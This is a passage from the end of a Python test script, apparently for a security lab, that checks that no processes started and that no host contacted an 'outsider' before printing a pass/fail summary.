    check_cli.run(check)
    check("the default path started no process on any host", not any(starts().values()), str(starts()))
    lookups()
    check("the lookups started no process", not any(starts().values()), str(starts()))
    commands()
    secrets()
    check("nothing above touched the outsider", not log("outsider", "http"))
    if "--no-scanners" not in sys.argv[1:]:
        scanners()
        check_cli.walk(check, kali)
        check("no scanner touched the outsider", not log("outsider", "http"))
    # A live run starts from empty logs, and the answers above hold the planted secrets.
    reset()
    print(f"\n{len(failures)} failed" + "".join(f"\n  {name}" for name in failures) if failures else "\nAll green.")
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
